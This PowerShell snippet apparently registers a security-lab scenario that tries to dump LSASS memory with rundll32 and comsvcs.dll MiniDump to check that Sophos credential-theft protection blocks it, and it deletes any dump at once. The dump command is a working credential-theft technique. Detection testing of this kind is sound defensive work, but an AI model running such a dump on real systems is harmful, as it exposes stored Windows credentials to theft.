# Credential access (LSASS dump attempt): rundll32 comsvcs.dll MiniDump against lsass. Sophos Intercept X
# Credential Theft Protection is expected to BLOCK this. The dump target is a temp path that is deleted
# immediately in a finally block AND by cleanup, so nothing is kept even in the event it is not blocked.
# The only goal is to trigger the detection; any output is destroyed at once.
Register-LabOpsScenario -Id 'cred-lsass-dump' -Run {
    param($ctx)
    $dst = Join-Path ([IO.Path]::GetTempPath()) 'labops-lsass.dmp'
    $lsass = Get-Process lsass -ErrorAction SilentlyContinue | Select-Object -First 1
    $pidVal = if ($lsass) { $lsass.Id } else { $PID }
    $rdArgs = "comsvcs.dll, MiniDump $pidVal `"$dst`" full"
    if ($ctx.dryRun) { return [pscustomobject]@{ wouldRun = 'rundll32.exe'; args = $rdArgs; target = $dst; note = 'expected blocked by Credential Theft Protection; any dump is deleted at once'; mechanism = 'comsvcs-minidump' } }
    $produced = $false
    try {
        Start-Process -FilePath 'rundll32.exe' -ArgumentList $rdArgs -WindowStyle Hidden -Wait -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
        if (Test-Path $dst) { $produced = $true }
    } finally {
        if (Test-Path $dst) { Remove-Item $dst -Force -ErrorAction SilentlyContinue }
    }
    [pscustomobject]@{ ran = 'rundll32.exe comsvcs MiniDump'; targetPid = $pidVal; dumpProduced = $produced; dumpRemoved = (-not (Test-Path $dst)); note = $(if ($produced) { 'dump was produced and immediately deleted' } else { 'blocked or produced nothing' }); mechanism = 'comsvcs-minidump' }
} -Cleanup {
    $dst = Join-Path ([IO.Path]::GetTempPath()) 'labops-lsass.dmp'
    if (Test-Path $dst) { Remove-Item $dst -Force -ErrorAction SilentlyContinue }
}
